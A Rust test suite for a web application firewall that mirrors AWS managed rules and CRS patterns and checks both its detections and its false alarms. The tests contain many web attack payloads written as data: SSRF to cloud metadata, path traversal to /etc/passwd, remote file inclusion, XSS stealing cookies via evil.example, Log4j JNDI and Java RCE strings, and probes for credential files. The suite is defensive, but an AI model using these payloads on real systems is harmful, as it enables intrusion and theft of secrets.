use std::collections::BTreeMap;
use std::hint::black_box;
use std::time::{Duration, Instant};

use super::catalog::{Action, Actions, Family, RuleId, RULES};
use super::hints::hints;
use super::{crs, Checks, Finding, BODY_WINDOW};

/// Every rule, only counting.
fn all_rules() -> Checks {
    let mut actions = Actions::default();
    for id in RuleId::all() {
        actions.set(id, Action::Count);
    }
    Checks::new(actions)
}

/// What a request meets, wherever it is.
fn findings(checks: &Checks, head: &[u8], body: &[u8]) -> Vec<Finding> {
    let met = checks.head(head, &[], |_| false, true);
    let mut found = met.rules;
    if let Some(of) = met.body {
        let window = &body[..body.len().min(BODY_WINDOW)];
        let more = body.len() > window.len();
        found.extend(checks.body(&of, window, more, true));
    }
    found
}

/// A request like those of browsers, with these headers added.
fn request(method: &str, target: &str, headers: &str, body: &[u8]) -> Vec<u8> {
    let mut head = format!("{method} {target} HTTP/1.1\r\nHost: app.example.com\r\n");
    if !headers.to_ascii_lowercase().contains("user-agent:") {
        head += "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36\r\n";
    }
    head += headers;
    if !body.is_empty() {
        head += &format!("Content-Length: {}\r\n", body.len());
    }
    head += "\r\n";
    head.into_bytes()
}

/// The names of the rules a request meets.
fn names(checks: &Checks, method: &str, target: &str, headers: &str, body: &[u8]) -> Vec<String> {
    let head = request(method, target, headers, body);
    let mut names: Vec<String> = Vec::new();
    for finding in findings(checks, &head, body) {
        let name = finding.rule.rule().name.to_string();
        if !names.contains(&name) {
            names.push(name);
        }
    }
    names
}

/// The CRS comes with tests of each of its rules: the patterns must behave in
/// here as they do there.
#[test]
fn the_tests_of_the_crs_pass() {
    /// Not found on purpose.
    const GIVEN_UP: &[(u64, &[u64])] = &[
        // A path in a header: no rule of AWS looks for files there.
        (930_100, &[1, 4]),
        (930_110, &[1]),
        // The changes that `update_crs.py` makes, and explains: `pattern=`,
        (941_130, &[20]),
        // a script in a style, with spaces everywhere: only for IE 7,
        (941_140, &[9]),
        // `javascript: ` as in a sentence,
        (941_170, &[3]),
        (941_210, &[1, 2, 3, 7]),
        // "willing to import (and perhaps ...)", `import { a } from "b"`.
        (941_390, &[10, 11]),
    ];

    let checks = all_rules();
    let saved = include_str!("../../../tests/fixtures/firewall/crs-tests.json");
    let cases: Vec<serde_json::Value> = serde_json::from_str(saved).unwrap();
    assert!(cases.len() > 300);
    let mut wrong: BTreeMap<(u64, &str), Vec<u64>> = BTreeMap::new();
    for case in &cases {
        let (rule, test) = (
            case["rule"].as_u64().unwrap(),
            case["test"].as_u64().unwrap(),
        );
        let mut headers = String::new();
        for header in case["headers"].as_array().into_iter().flatten() {
            let (name, value) = (header[0].as_str().unwrap(), header[1].as_str().unwrap());
            headers += &format!("{name}: {value}\r\n");
        }
        let body = case["data"].as_str().unwrap_or("").as_bytes();
        // ModSecurity takes a body for a form when nothing else is said.
        if !body.is_empty() && !headers.to_ascii_lowercase().contains("content-type:") {
            headers += "Content-Type: application/x-www-form-urlencoded\r\n";
        }
        let (method, uri) = (
            case["method"].as_str().unwrap(),
            case["uri"].as_str().unwrap(),
        );
        let head = request(method, uri, &headers, body);
        let found = findings(&checks, &head, body);
        let hit = found.iter().any(|one| u64::from(one.pattern) == rule);
        let expected = case["hit"].as_bool().unwrap();
        if hit != expected {
            let what = if expected { "missed" } else { "false alarm" };
            wrong.entry((rule, what)).or_default().push(test);
        }
    }
    let given_up: BTreeMap<_, _> = GIVEN_UP
        .iter()
        .map(|(rule, tests)| ((*rule, "missed"), tests.to_vec()))
        .collect();
    assert_eq!(wrong, given_up);
}

const FORM: &str = "Content-Type: application/x-www-form-urlencoded\r\n";
const JSON: &str = "Content-Type: application/json; charset=utf-8\r\n";
const XML: &str = "Content-Type: text/xml\r\n";
const PARTS: &str = "Content-Type: multipart/form-data; boundary=b\r\n";

/// Method, target, headers, body.
type Request = (&'static str, &'static str, &'static str, &'static [u8]);

/// For each rule, requests that meet it.
#[rustfmt::skip]
const ATTACKS: &[(&str, &[Request])] = &[
    ("NoUserAgent_HEADER", &[
        ("GET", "/", "User-Agent:\r\n", b""),
        ("GET", "/", "user-agent:   \r\n", b""),
    ]),
    ("UserAgent_BadBots_HEADER", &[
        ("GET", "/", "User-Agent: Mozilla/5.0 (compatible; Nmap Scripting Engine)\r\n", b""),
        ("GET", "/", "User-Agent: Nessus SOAP\r\n", b""),
        ("GET", "/", "User-Agent: sqlmap/1.8#stable (https://sqlmap.org)\r\n", b""),
        ("GET", "/", "user-agent: Nuclei - Open-source project\r\n", b""),
        ("GET", "/", "User-Agent: User-Agent\r\n", b""),
    ]),
    ("EC2MetaDataSSRF_QUERYARGUMENTS", &[
        ("GET", "/fetch?url=http://169.254.169.254/latest/meta-data/iam/", "", b""),
        ("GET", "/fetch?url=http%3A%2F%2F169.254.169.254%2F", "", b""),
        ("GET", "/fetch?url=http://2852039166/latest/", "", b""),
        ("GET", "/fetch?url=http://0xa9.0xfe.43518/", "", b""),
        ("GET", "/fetch?url=http://[fd00:ec2::254]/latest/", "", b""),
        ("GET", "/fetch?url=//metadata.google.internal/computeMetadata/v1/", "", b""),
        ("GET", "/fetch?host=169.254.169.254&port=80", "", b""),
        ("GET", "/fetch?url=http%3A%2F%2F169%E3%80%82254%E3%80%82169%E3%80%82254", "", b""),
    ]),
    ("EC2MetaDataSSRF_URIPATH", &[
        ("GET", "/proxy/http://169.254.169.254/latest/user-data", "", b""),
        ("GET", "/proxy/169.254.169.254/", "", b""),
    ]),
    ("EC2MetaDataSSRF_COOKIE", &[
        ("GET", "/", "Cookie: a=1; next=http://169.254.169.254/latest/\r\n", b""),
    ]),
    ("EC2MetaDataSSRF_BODY", &[
        ("POST", "/", JSON, br#"{"webhook":"http:\/\/169.254.169.254\/latest\/"}"#),
        ("POST", "/", FORM, b"webhook=http%3A%2F%2Finstance-data%2Flatest%2F"),
        ("POST", "/", XML, b"<a><b href=\"http://169.254.169.254/\"/></a>"),
    ]),
    ("GenericLFI_QUERYARGUMENTS", &[
        ("GET", "/?page=../../etc/passwd", "", b""),
        ("GET", "/?page=..%2F..%2Fapp", "", b""),
        ("GET", "/?page=%252e%252e%252fapp", "", b""),
        ("GET", "/?page=..%5C..%5Cboot.ini", "", b""),
        ("GET", "/?page=%c0%ae%c0%ae%c0%afx", "", b""),
        ("GET", "/?page=/etc/passwd", "", b""),
        ("GET", "/?page=/etc//./shadow", "", b""),
        ("GET", "/?page=/proc/self/environ", "", b""),
        ("GET", "/?page=php://filter/convert.base64-encode/resource=index", "", b""),
        ("GET", "/?page=C:%5CWindows%5CSystem32%5Cdrivers", "", b""),
    ]),
    ("GenericLFI_URIPATH", &[
        ("GET", "/static/../../etc/hosts", "", b""),
        ("GET", "/static/%2e%2e/%2e%2e/x", "", b""),
        ("GET", "/static/..%5c..%5cx", "", b""),
        ("GET", "/cgi-bin/.%2e/%2e%2e/bin/sh", "", b""),
        ("GET", "/files/etc/passwd", "", b""),
        ("GET", "/x/..;/manager/html", "", b""),
    ]),
    ("GenericLFI_BODY", &[
        ("POST", "/", FORM, b"file=../x"),
        ("POST", "/", JSON, br#"{"file":"..\/x"}"#),
        ("POST", "/", JSON, br#"{"a":[{"file":"\u002e\u002e/x"}]}"#),
        ("POST", "/", PARTS, b"--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"../a.php\"\r\n\r\nx\r\n--b--"),
        ("POST", "/", XML, b"<!DOCTYPE a [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><a>&x;</a>"),
    ]),
    ("RestrictedExtensions_URIPATH", &[
        ("GET", "/server.log", "", b""),
        ("GET", "/app/Config.INI", "", b""),
        ("GET", "/index.php.bak", "", b""),
        ("GET", "/dump%2Esql?x=1", "", b""),
        ("GET", "/x/..;/debug.log", "", b""),
        ("GET", "/app.ini%00.png", "", b""),
        ("GET", "/app.ini;jsessionid=1", "", b""),
    ]),
    ("RestrictedExtensions_QUERYARGUMENTS", &[
        ("GET", "/download?file=server.log", "", b""),
        ("GET", "/download?a=1&file=%2Fsrv%2Fdb%2Emdb", "", b""),
        ("GET", "/download?file=app.ini%00.png", "", b""),
    ]),
    ("GenericRFI_QUERYARGUMENTS", &[
        ("GET", "/?page=http://1.2.3.4/shell.txt", "", b""),
        ("GET", "/?page=ftp%3A%2F%2F1.2.3.4%2Fx", "", b""),
        ("GET", "/?page=file://127.0.0.1/c$/x", "", b""),
        ("GET", "/?a=b&page=HTTPS://3232235777/", "", b""),
    ]),
    ("GenericRFI_URIPATH", &[
        ("GET", "/include/http://1.2.3.4/x", "", b""),
    ]),
    ("GenericRFI_BODY", &[
        ("POST", "/", FORM, b"x=1&page=http://1.2.3.4/x"),
        ("POST", "/", JSON, br#"{"page":"http:\/\/1.2.3.4\/x"}"#),
    ]),
    ("CrossSiteScripting_QUERYARGUMENTS", &[
        ("GET", "/?q=<script>alert(\"hello\")</script>", "", b""),
        ("GET", "/?q=%3Cscript%3Ealert(1)%3C/script%3E", "", b""),
        ("GET", "/?q=%253Cscript%253E", "", b""),
        ("GET", "/?q=%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E", "", b""),
        ("GET", "/?q=%22+onmouseover%3D%22alert(1)", "", b""),
        ("GET", "/?q=%22autofocus/onfocus=alert(1)//", "", b""),
        ("GET", "/?next=javascript:alert(1)", "", b""),
        ("GET", "/?next=java%09script:alert(1)", "", b""),
        ("GET", "/?next=%26%23106%3Bavascript%3Aalert(1)", "", b""),
        ("GET", "/?q=%3Csvg/onload=alert(1)%3E", "", b""),
        ("GET", "/?q=%EF%BC%9Cscript%EF%BC%9Ealert(1)", "", b""),
        ("GET", "/?q=%u003cscript%u003e", "", b""),
        ("GET", "/?q=%27%3Balert(document.cookie)//", "", b""),
        ("GET", "/?q=%3Ciframe%20src=//evil.example%3E", "", b""),
        ("GET", "/?q=data:text/html,%3Cb%3E", "", b""),
        ("GET", "/?q=self%5B%27al%27%2B%27ert%27%5D(1)", "", b""),
        ("GET", "/?<script>alert(1)</script>", "", b""),
    ]),
    ("CrossSiteScripting_URIPATH", &[
        ("GET", "/%3Cscript%3Ealert(1)%3C/script%3E", "", b""),
        ("GET", "/x/%22onmouseover=alert(1)//", "", b""),
    ]),
    ("CrossSiteScripting_COOKIE", &[
        ("GET", "/", "Cookie: theme=<script>alert(1)</script>\r\n", b""),
        ("GET", "/", "Cookie: a=1; theme=%3Csvg%20onload%3Dalert(1)%3E\r\n", b""),
    ]),
    ("CrossSiteScripting_HEADER", &[
        ("GET", "/", "User-Agent: <script>alert(1)</script>\r\n", b""),
        ("GET", "/", "Referer: https://x.example/?<img src=x onerror=alert(1)>\r\n", b""),
        ("GET", "/", "X-Name: %3Cscript%3Ealert(1)\r\n", b""),
        ("GET", "/", "X-Name: <img src=x onerror=alert(1)>\r\n", b""),
    ]),
    ("CrossSiteScripting_BODY", &[
        ("POST", "/", FORM, b"comment=%3Cscript%3Ealert(1)%3C%2Fscript%3E"),
        ("POST", "/", JSON, br#"{"comment":"\u003cscript\u003ealert(1)"}"#),
        ("POST", "/", JSON, br#"{"comment":"<img src=\"x\" onerror=\"alert(1)\">"}"#),
        ("POST", "/", XML, b"<c>&lt;script&gt;alert(1)&lt;/script&gt;</c>"),
        ("POST", "/", XML, b"<c><![CDATA[<svg onload=alert(1)>]]></c>"),
        ("POST", "/", PARTS, b"--b\r\nContent-Disposition: form-data; name=\"c\"\r\n\r\n<script>alert(1)</script>\r\n--b--"),
        ("POST", "/", "Content-Type: text/plain\r\n", b"<script src=//evil.example/x.js></script>"),
        // It says XML and is not: nothing is taken for a tag to skip.
        ("POST", "/", XML, b"comment=<script>alert(1)</script>"),
        ("POST", "/", "", br#"{"comment":"<script>alert(1)"}"#),
    ]),
    ("JavaDeserializationRCE_HEADER", &[
        ("POST", "/", "X-Run: (java.lang.Runtime).getRuntime().exec(\"whoami\")\r\n", b""),
        ("POST", "/", "spring.cloud.function.routing-expression: T(java.net.InetAddress)\r\n", b""),
        ("GET", "/", "Cookie: x=java.lang.ProcessBuilder\r\n", b""),
    ]),
    ("JavaDeserializationRCE_QUERYSTRING", &[
        ("GET", "/?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x", "", b""),
        ("GET", "/?x=T(java.lang.Runtime).getRuntime().exec(1)", "", b""),
    ]),
    ("JavaDeserializationRCE_URIPATH", &[
        ("GET", "/%24%7B%28%23a%3D%40java.lang.Runtime%40getRuntime%28%29%29%7D/", "", b""),
    ]),
    ("JavaDeserializationRCE_BODY", &[
        ("POST", "/", FORM, b"class.module.classLoader.DefaultAssertionStatus=x"),
        ("POST", "/", XML, b"<java><object class=\"java.lang.ProcessBuilder\"/></java>"),
        ("POST", "/", JSON, br#"{"x":"org.apache.InvokerTransformer Runtime"}"#),
    ]),
    ("PROPFIND_METHOD", &[("PROPFIND", "/", "", b"")]),
    ("ExploitablePaths_URIPATH", &[
        ("GET", "/WEB-INF/web.xml", "", b""),
        ("GET", "/web-inf/", "", b""),
        ("GET", "/.env", "", b""),
        ("GET", "/api/.env.production", "", b""),
        ("GET", "/.git/config", "", b""),
        ("GET", "/%2egit/HEAD", "", b""),
        ("GET", "//.git//config", "", b""),
        ("GET", "/x/..;/WEB-INF/web.xml", "", b""),
        ("GET", "/wp-config.php~", "", b""),
        ("GET", "/backup.sql.gz", "", b""),
        ("GET", "/.aws/credentials", "", b""),
        ("GET", "/phpinfo.php", "", b""),
        ("GET", "/.claude/settings.json", "", b""),
    ]),
    ("Log4JRCE_HEADER", &[
        ("GET", "/", "User-Agent: ${jndi:ldap://example.com/}\r\n", b""),
        ("GET", "/", "Referer: ${jndi:ldap://example.com/}\r\n", b""),
        ("GET", "/", "X-Api-Version: ${${lower:j}ndi:ldap://example.com/}\r\n", b""),
        ("GET", "/", "${jndi:dns://example.com}: x\r\n", b""),
        ("GET", "/", "Cookie: a=%24%7Bjndi%3Aldap%3A%2F%2Fexample.com%7D\r\n", b""),
    ]),
    ("Log4JRCE_QUERYSTRING", &[
        ("GET", "/?x=${jndi:ldap://example.com/}", "", b""),
        ("GET", "/?x=%24%7B%24%7B%3A%3A-j%7Dndi%3Aldap%3A%2F%2Fexample.com%7D", "", b""),
    ]),
    ("Log4JRCE_URIPATH", &[
        ("GET", "/$%7Bjndi:ldap://example.com/%7D", "", b""),
    ]),
    ("Log4JRCE_BODY", &[
        ("POST", "/", FORM, b"u=%24%7Bjndi%3Aldap%3A%2F%2Fexample.com%2F%7D"),
        ("POST", "/", JSON, br#"{"u":"\u0024{jndi:ldap:\/\/example.com\/}"}"#),
    ]),
    ("ReactJSRCE_BODY", &[
        ("POST", "/", "Next-Action: x\r\nContent-Type: multipart/form-data; boundary=b\r\n",
            b"--b\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n{\"then\":\"$1:__proto__:then\",\"status\":\"resolved_model\",\"_response\":\"$@1\"}\r\n--b--"),
        ("POST", "/", "rsc-action-id: x\r\n", br#"{"status" : "resolved_model","x":"$@1"}"#),
        ("POST", "/", "Next-Action: x\r\n", br#"{"\u0073tatus":"resolved\u005fmodel","x":"$@1"}"#),
    ]),
    ("Java4Shell_BODY", &[
        ("POST", "/", JSON, concat!("{\"data\":\"", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "=\"}").as_bytes()),
        ("POST", "/", FORM, concat!("data=", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "A%3D%3D").as_bytes()),
    ]),
    ("Java4Shell_QUERYARGUMENTS", &[
        ("GET", concat!("/?q=", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "%3D"), "", b""),
        ("GET", concat!("/?q=", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "AA="), "", b""),
    ]),
    ("Java4Shell_HEADER", &[
        ("GET", "/", concat!("X-Token: ", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "=\r\n"), b""),
        ("GET", "/", concat!("Cookie: a=1; KEYCLOAK_IDENTITY=eyJhIjoxfQ.", "AAAAAAAAAAAAAAAAAAAAA_AAAAAAAAAAAAAAAAAAAAAAAA-AAAAAAAAAAAAAAAAA", "=.x\r\n"), b""),
    ]),
    ("Java4Shell_AUTHORIZATION_HEADER", &[
        ("GET", "/", concat!("Authorization: Basic ", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "=\r\n"), b""),
        ("GET", "/", concat!("Proxy-Authorization: Basic ", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "A=\r\n"), b""),
    ]),
    ("Ruby2Shell_MethodOverride_BODY", &[
        ("POST", "/", FORM, b"x=1&_method=%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF%DF"),
        ("POST", "/", FORM, b"%5Fmethod=a\xdf\xdf\xdf\xdf\xdf\xdf\xdfb\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf"),
    ]),
    ("Ruby2Shell_MULTIPARTMETHOD", &[
        ("POST", "/", PARTS, b"--b\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\n1\r\n--b\r\nContent-Disposition: form-data; name=\"_method\"\r\nContent-Type: text/plain; charset=iso-8859-1\r\n\r\n\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\r\n--b--"),
        ("POST", "/", PARTS, b"--b\r\nContent-Disposition: form-data; name=\"_meth\\od\"\r\n\r\n\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\xdf\r\n--b--"),
    ]),
];

/// Rules that need more than a line of a table.
const APART: [&str; 10] = [
    "AWSManagedIPReputationList",
    "AWSManagedReconnaissanceList",
    "AWSManagedIPDDoSList",
    "SizeRestrictions_QUERYSTRING",
    "SizeRestrictions_Cookie_HEADER",
    "SizeRestrictions_BODY",
    "SizeRestrictions_URIPATH",
    "Host_localhost_HEADER",
    "ApacheMod_HTTP2",
    "Ruby2Shell_METHODOVERRIDE_HEADER",
];

#[test]
fn every_rule_finds_what_it_is_for() {
    let checks = all_rules();
    let mut missed = Vec::new();
    for (rule, requests) in ATTACKS {
        for (method, target, headers, body) in *requests {
            let found = names(&checks, method, target, headers, body);
            if !found.iter().any(|name| name == rule) {
                let body = String::from_utf8_lossy(body);
                missed.push(format!(
                    "{rule}: {method} {target} {headers:?} {body}: {found:?}"
                ));
            }
        }
    }
    assert!(missed.is_empty(), "{}", missed.join("\n"));
    let mut tested: Vec<_> = ATTACKS.iter().map(|(rule, _)| *rule).chain(APART).collect();
    let mut all: Vec<_> = RULES.iter().map(|rule| rule.name).collect();
    tested.sort();
    all.sort();
    assert_eq!(tested, all);
}

/// A WAF that stops honest people is one that gets turned off.
#[test]
fn honest_requests_meet_no_rule() {
    let checks = all_rules();
    let text = include_str!("../../../tests/fixtures/firewall/honest-requests.txt");
    let mut wrong = Vec::new();
    let mut count = 0;
    for case in text.split("\n### ").skip(1) {
        count += 1;
        let (title, request) = case.split_once('\n').unwrap();
        let request = request.trim_end();
        let (head, body) = request.split_once("\n\n").unwrap_or((request, ""));
        let (line, headers) = head.split_once('\n').unwrap_or((head, ""));
        let mut parts = line.split(' ');
        let (method, target) = (parts.next().unwrap(), parts.next().unwrap());
        assert_eq!(
            (parts.next(), parts.next()),
            (Some("HTTP/1.1"), None),
            "{title}"
        );
        let mut lines = headers
            .replace("User-Agent: -", "User-Agent:")
            .replace('\n', "\r\n");
        if !lines.is_empty() {
            lines += "\r\n";
        }
        let expected: Vec<&str> = match title.split_once('[') {
            Some((_, names)) => names.trim_end_matches(']').split(", ").collect(),
            None => Vec::new(),
        };
        let head = super::tests::request(method, target, &lines, body.as_bytes());
        for finding in findings(&checks, &head, body.as_bytes()) {
            if !expected.contains(&finding.rule.rule().name) {
                let Finding {
                    rule,
                    pattern,
                    quote,
                    ..
                } = finding;
                wrong.push(format!("{title}: {} {pattern} {quote:?}", rule.rule().name));
            }
        }
    }
    assert!(count > 50, "{count}");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

fn of_rules(actions: &[(&str, Action)]) -> Checks {
    let mut all = Actions::default();
    for (name, action) in actions {
        all.set(RuleId::named(name).unwrap(), *action);
    }
    Checks::new(all)
}

#[test]
fn the_sender_is_looked_up_in_the_lists() {
    let checks = all_rules();
    let head = request("GET", "/", "", b"");
    for (list, rule) in APART.iter().take(3).enumerate() {
        let met = checks.head(&head, &[], |one| one == list, true).rules;
        let met: Vec<_> = met.iter().map(|one| one.rule.rule().name).collect();
        assert_eq!(met, [*rule]);
    }
    // Nobody is looked up for a rule that is off.
    let met = of_rules(&[("AWSManagedIPDDoSList", Action::Block)]);
    let met = met.head(
        &head,
        &[],
        |list| {
            assert_eq!(list, 2);
            false
        },
        true,
    );
    assert!(met.rules.is_empty());
}

/// AWS counts bytes, and so does this: what is exactly as long as allowed is
/// fine.
#[test]
fn sizes_are_the_ones_of_aws() {
    let checks = all_rules();
    let long = |len: usize| "a".repeat(len);
    let chunked = "Transfer-Encoding: chunked\r\n";
    for (over, expected) in [(0, false), (1, true)] {
        let met = |rule: &str, method, target: &str, headers: &str, body: &str| {
            let found = if headers == chunked {
                let head = format!("{method} {target} HTTP/1.1\r\nUser-Agent: x\r\n{headers}\r\n");
                let found = findings(&checks, head.as_bytes(), body.as_bytes());
                found
                    .iter()
                    .map(|one| one.rule.rule().name.to_string())
                    .collect()
            } else {
                names(&checks, method, target, headers, body.as_bytes())
            };
            let all: &[&str] = if expected { &[rule] } else { &[] };
            assert_eq!(found, all, "{rule} {over}");
        };
        let path = format!("/{}", long(1023 + over));
        met("SizeRestrictions_URIPATH", "GET", &path, "", "");
        met(
            "SizeRestrictions_URIPATH",
            "GET",
            &format!("{path}?a=1"),
            "",
            "",
        );
        met(
            "SizeRestrictions_QUERYSTRING",
            "GET",
            &format!("/?{}", long(2048 + over)),
            "",
            "",
        );
        let cookies = format!(
            "Cookie: {}\r\nCookie: {}\r\n",
            long(10_000),
            long(240 + over)
        );
        met("SizeRestrictions_Cookie_HEADER", "GET", "/", &cookies, "");
        met("SizeRestrictions_BODY", "POST", "/", "", &long(8192 + over));
        met(
            "SizeRestrictions_BODY",
            "POST",
            "/",
            chunked,
            &long(8192 + over),
        );
    }
}

/// Backends do not agree on what a doubtful type is: what one of them may read in
/// a body is looked at. In an XML, and only there, some of it is left out.
#[test]
fn a_doubtful_type_hides_nothing() {
    let checks = all_rules();
    let form = "<&q=%3Cscript%3Ealert(1)%3C/script%3E";
    let parts = "<\r\n--b\r\nContent-Disposition: form-data; name=q\r\n\r\n\
                 <script>alert(1)</script>\r\n--b--\r\n";
    let met = |headers: &str, body: &str| names(&checks, "POST", "/", headers, body.as_bytes());
    let rule = ["CrossSiteScripting_BODY"];
    for (types, body) in [
        (
            &["application/x-www-form-urlencoded", "application/xml"][..],
            form,
        ),
        (
            &["application/xml", "application/x-www-form-urlencoded"],
            form,
        ),
        (
            &[
                "text/xml",
                "text/plain",
                "application/x-www-form-urlencoded",
            ],
            form,
        ),
        // PHP reads no further than the comma, or the space.
        (&["application/x-www-form-urlencoded,/xml"], form),
        (&["application/x-www-form-urlencoded, text/xml"], form),
        (&["application/x-www-form-urlencoded text/xml"], form),
        (&["Application/X-WWW-Form-Urlencoded\t;/xml"], form),
        // Others only look for the word.
        (&["text/xml; application/x-www-form-urlencoded"], form),
        (&["text/xml, application/x-www-form-urlencoded"], form),
        (&["multipart/form-data; boundary=b", "text/xml"], parts),
        (&["text/xml", "multipart/form-data; boundary=b"], parts),
        (&["text/xml; multipart/form-data; boundary=b"], parts),
    ] {
        let headers: String = types
            .iter()
            .map(|t| format!("Content-Type: {t}\r\n"))
            .collect();
        assert_eq!(met(&headers, body), rule, "{types:?}");
    }
    let xml = "<a:x xmlns:a='http://a.example/x'><script>1</script></a:x>";
    for types in [
        "text/xml; charset=utf-8",
        "application/soap+xml; action=\"urn:x\"",
    ] {
        assert_eq!(
            met(&format!("Content-Type: {types}\r\n"), xml),
            [""; 0],
            "{types}"
        );
    }
}

#[test]
fn a_method_override_is_for_methods() {
    let checks = all_rules();
    let met = |name: &str, sharps: usize| {
        let mut head = format!("POST / HTTP/1.1\r\nUser-Agent: x\r\n{name}: ").into_bytes();
        head.extend(vec![0xdf; sharps]);
        head.extend_from_slice(b"\r\n\r\n");
        let found = findings(&checks, &head, b"");
        found
            .iter()
            .map(|one| one.rule.rule().name)
            .collect::<Vec<_>>()
    };
    let rule = "Ruby2Shell_METHODOVERRIDE_HEADER";
    assert_eq!(met("X-HTTP-Method-Override", 21), [rule]);
    assert_eq!(met("x-http-method-override", 40), [rule]);
    assert_eq!(met("X-HTTP-Method-Override", 20), [""; 0]);
    assert_eq!(met("X-Name", 21), [""; 0]);
}

/// Rules that a request to a vhost can never meet are there only to be named in
/// the files, with the reason.
#[test]
fn what_cannot_happen_is_not_looked_for() {
    let covered: Vec<_> = RULES
        .iter()
        .filter(|rule| matches!(rule.family, Family::Covered(_)))
        .map(|rule| rule.name)
        .collect();
    assert_eq!(covered, ["Host_localhost_HEADER", "ApacheMod_HTTP2"]);
    let all: Vec<_> = covered.iter().map(|name| (*name, Action::Block)).collect();
    let head = b"GET / HTTP/1.1\r\nHost: localhost\r\nContent-Length: 1\r\n\r\n";
    let met = of_rules(&all).head(head, &[], |_| true, true);
    assert!(met.rules.is_empty() && met.body.is_none());
}

/// Whoever is refused costs the least; who only looks wants to know it all.
#[test]
fn the_search_ends_with_the_first_refusal() {
    let target = "/?q=<script>alert(1)</script>&x=${jndi:ldap://a.example/}";
    let head = request(
        "GET",
        target,
        "Cookie: a=<script>alert(1)</script>\r\n",
        b"",
    );
    let xss = "CrossSiteScripting_QUERYARGUMENTS";
    let (log4j, cookie) = ("Log4JRCE_QUERYSTRING", "CrossSiteScripting_COOKIE");
    let met = |actions: [Action; 3], every| {
        let checks = of_rules(&[(xss, actions[0]), (log4j, actions[1]), (cookie, actions[2])]);
        let mut found = Vec::new();
        for one in checks.head(&head, &[], |_| false, every).rules {
            let name = one.rule.rule().name;
            if !found.contains(&name) {
                found.push(name);
            }
        }
        found.sort();
        found
    };
    use Action::*;
    let all = [cookie, xss, log4j];
    assert_eq!(met([Block; 3], true), all);
    assert_eq!(met([Count; 3], false), all);
    assert_eq!(met([Disabled, Count, Count], false), [cookie, log4j]);
    assert!(!met([Block; 3], false).contains(&cookie));
    assert!(!met([Count, Block, Block], false).contains(&cookie));
    assert_eq!(met([Count, Count, Block], false), all);
}

/// Only a body that may refuse its request is worth holding.
#[test]
fn a_body_is_waited_for_only_by_who_may_refuse_it() {
    use Action::*;
    let waits = |actions: &[(&str, Action)], length: &str| {
        let head = format!("POST / HTTP/1.1\r\nHost: a\r\n{length}\r\n\r\n");
        let checks = of_rules(actions);
        let body = checks.head(head.as_bytes(), &[], |_| false, false).body;
        body.map(|body| checks.may_block(&body))
    };
    let (known, unknown) = ("Content-Length: 9", "Transfer-Encoding: chunked");
    let (size, xss) = ("SizeRestrictions_BODY", "CrossSiteScripting_BODY");
    for (actions, length, expected) in [
        (&[(xss, Block)][..], known, Some(true)),
        (&[(xss, Block)], unknown, Some(true)),
        (&[(xss, Count)], known, Some(false)),
        (&[(xss, Count), (size, Block)], unknown, Some(true)),
        // How long it is has been told.
        (&[(xss, Count), (size, Block)], known, Some(false)),
        (&[("Log4JRCE_HEADER", Block)], known, None),
        (&[(xss, Block)], "Content-Length: 0", None),
        (&[(xss, Block)], "X: 1", None),
    ] {
        assert_eq!(waits(actions, length), expected, "{actions:?} {length}");
    }
}

/// Texts made to cost as much as they can: whatever starts a pattern, over and
/// over or followed by what keeps the search going.
fn hostile_texts(len: usize) -> Vec<Vec<u8>> {
    let mut seeds: Vec<Vec<u8>> = Vec::new();
    let saved = include_str!("../../../tests/fixtures/firewall/crs-tests.json");
    let cases: Vec<serde_json::Value> = serde_json::from_str(saved).unwrap();
    for case in &cases {
        let headers = case["headers"].as_array().into_iter().flatten();
        let texts = headers
            .map(|header| &header[1])
            .chain([&case["data"], &case["uri"]]);
        seeds.extend(texts.filter_map(|text| Some(text.as_str()?.into())));
    }
    for regex in crs::PATTERNS.iter().flat_map(|pattern| pattern.all) {
        seeds.extend(hints(regex).into_iter().flatten());
    }
    let marks = [
        "&",
        "&l",
        "&#",
        "&#1",
        "%",
        "%25",
        "%u",
        "+",
        "\\",
        "\\u{",
        "\\u003c",
        "/",
        "/.",
        "//",
        "<",
        "<a ",
        "<!--",
        "=",
        "\"",
        "'",
        "\"status\":\"resolved_model\"$@",
        "\n--",
        "\n--\r\n\r\n",
        "://",
        "http://1.",
        "http://1.2.3.4 ",
        "name=",
        "\n",
        "\0",
        "a",
        " ",
        ";",
        "${",
        "(",
        "content-\"\n",
        "]]>",
        "<![CDATA[",
        "a=&",
        ".",
        "=.",
        "on",
        "x-",
        "@",
        "j a v a",
        "S",
    ];
    seeds.extend(marks.map(|mark| mark.into()));
    seeds.extend([
        vec![0xdf],
        vec![0xc0, 0xae],
        [&[b'A'; 64][..], b"-=."].concat(),
    ]);
